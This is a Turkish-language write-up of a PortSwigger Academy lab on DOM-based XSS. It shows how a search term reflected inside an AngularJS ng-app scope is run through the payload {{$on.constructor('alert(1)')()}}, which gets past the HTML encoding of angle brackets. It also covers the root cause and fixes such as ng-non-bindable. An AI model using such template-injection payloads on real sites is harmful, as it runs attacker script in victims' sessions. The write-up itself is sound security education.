---
title: "DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded"
short_title: "DOM XSS · AngularJS expression"
slug: dom-xss-angularjs-expression
order: 14
date: 2026-12-06
platform: "PortSwigger Academy"
lab_url: "https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-angularjs-expression"
category: "Cross-Site Scripting"
difficulty: "Practitioner"
tags: [xss, dom-xss, angularjs, owasp-a03]
description: "Sayfa AngularJS kullanıyor ve arama terimi ng-app kapsamında HTML içine yansıtılıyor; açılı parantez ve çift tırnak kodlansa da AngularJS şablon ifadesi ile kod çalıştırılabiliyor."
tldr:
  vuln: "`search` parametresinde DOM XSS (AngularJS şablon ifadesi bağlamı)"
  impact: "Kurbanın oturumunda keyfi JavaScript çalıştırma"
  root_cause: "Kullanıcı girdisi `ng-app` kapsamındaki DOM'a yazılıyor; AngularJS `{{ }}` ifadelerini otomatik olarak değerlendiriyor"
  fix: "Kullanıcı girdisini AngularJS kapsamı dışında tutmak, `ng-non-bindable` yönergesi veya AngularJS'ten vazgeçmek"
---

## Senaryo

Blog uygulamasının arama özelliği, aranan terimi sonuç sayfasında gösteriyor. Sayfa AngularJS framework'ünü kullanıyor. Hedef, `alert()` fonksiyonunu çağıran bir XSS saldırısı gerçekleştirmek.

## Keşif

Sayfa kaynağında `<body>` etiketinde `ng-app` özniteliği dikkat çekiyor:

```html
<body ng-app>
```

Bu, tüm sayfa gövdesinin bir AngularJS uygulaması olarak işlendiğini gösteriyor. AngularJS, DOM içindeki `{% raw %}{{ }}{% endraw %}` çift süslü parantez ifadelerini otomatik olarak bulur ve JavaScript olarak değerlendirir.

Arama yapıldığında terim HTML gövdesinde yansıyor:

```html
<h1>0 search results for 'test'</h1>
```

## Analiz

Öncelikle klasik XSS vektörleri denendiğinde:

```http
GET /?search=<script>alert(1)</script> HTTP/2
```

```html
<h1>0 search results for '&lt;script&gt;alert(1)&lt;/script&gt;'</h1>
```

Açılı parantezler (`<`, `>`) ve çift tırnaklar (`"`) HTML varlıklarına dönüştürülmüş. Yeni HTML etiketi enjekte etmek mümkün değil.

Ancak sayfa AngularJS kapsamında. AngularJS, `{% raw %}{{ }}{% endraw %}` içindeki ifadeleri bir sandbox ortamında değerlendirir. Eski AngularJS sürümlerinde (1.x) bu sandbox atlanabilir:

```http
GET /?search={% raw %}{{1+1}}{% endraw %} HTTP/2
```

```html
<h1>0 search results for '2'</h1>
```

Sayfa `2` gösteriyorsa AngularJS ifadeyi **değerlendirdi** demektir. `{% raw %}{{ }}{% endraw %}` karakterleri HTML'de özel bir anlam taşımaz; sunucu tarafındaki kodlama bunları etkilemez.

## İstismar

AngularJS 1.x sandbox'ını atlamak için `constructor` zinciri kullanılır. `$on` AngularJS scope'unda mevcut bir nesnedir ve `constructor` üzerinden `Function` yapıcısına erişim sağlar:

```text
{% raw %}{{$on.constructor('alert(1)')()}}{% endraw %}
```

Adım adım:
1. `$on` → AngularJS scope'undaki bir fonksiyon
2. `.constructor` → `Function` yapıcısına erişim
3. `('alert(1)')` → yeni bir fonksiyon oluşturur: `function(){ alert(1) }`
4. `()` → oluşturulan fonksiyonu çağırır

Payload URL'e yerleştirilir:

```text
https://<lab-id>.web-security-academy.net/?search={% raw %}{{$on.constructor('alert(1)')()}}{% endraw %}
```

Sayfa yüklendiğinde AngularJS ifadeyi değerlendirir ve `alert(1)` çalışır.

> **NOT** AngularJS sandbox'ı sürüme göre farklı bypass teknikleri gerektirir. AngularJS 1.6'dan itibaren sandbox kavramı kaldırıldı çünkü güvenlik sınırı olarak tasarlanmadığı kabul edildi. Bu payload AngularJS 1.x'in yaygın sürümlerinde çalışır.
{: .note }

## Kök neden

İki faktör bir araya geliyor:

1. **AngularJS kapsamı:** `ng-app` özniteliği sayfa gövdesinin tamamını AngularJS uygulaması olarak işaretliyor. Framework, DOM'daki `{% raw %}{{ }}{% endraw %}` ifadelerini otomatik olarak tarayıp değerlendiriyor.
2. **Kullanıcı girdisi kapsam içinde:** Arama terimi, `ng-app` kapsamındaki HTML'e yazılıyor. AngularJS bu girdiyi de tarar ve ifade olarak değerlendirir.

Sunucu tarafında uygulanan HTML kodlama (`<`, `>`, `"`) AngularJS ifadelerini engellemez çünkü `{`, `}`, `$`, `.` gibi karakterler kodlanmamıştır.

## Düzeltme

- **Kullanıcı girdisini AngularJS kapsamı dışında tutmak:** Girdi, `ng-non-bindable` yönergesiyle işaretlenmiş bir element içine yazılabilir:

```html
<h1 ng-non-bindable>0 search results for '<%= htmlEncode(search) %>'</h1>
```

`ng-non-bindable` yönergesi AngularJS'e bu elementin içeriğini derlememesini söyler.

- **AngularJS'ten vazgeçmek:** AngularJS (1.x) artık resmi destek almıyor ve bilinen sandbox bypass'ları var. Modern Angular (2+) bu ifade değerlendirme mekanizmasını kullanmaz.

- **CSP ek savunma olarak:** `unsafe-eval` içermeyen bir `script-src` politikası AngularJS'in expression evaluation mekanizmasını kısıtlar; ancak AngularJS'in bazı bypass yöntemleri CSP'yi de aşabilir.

## Çıkarımlar

- XSS yalnızca HTML etiketi enjeksiyonu değildir. Framework'lerin şablon ifade mekanizmaları (AngularJS `{% raw %}{{ }}{% endraw %}`, Vue `{% raw %}{{ }}{% endraw %}` vb.) ayrı bir saldırı yüzeyi oluşturur.
- Sunucu tarafında açılı parantezleri kodlamak bu saldırıyı engellemez; `{% raw %}{{ }}{% endraw %}` karakterleri HTML'de zararsızdır ama AngularJS için anlamlıdır.
- Sayfanın hangi JavaScript framework'lerini kullandığını tespit etmek (DevTools'ta `angular.version`, `ng-app`, `ng-controller` gibi işaretler) test stratejisini belirler.
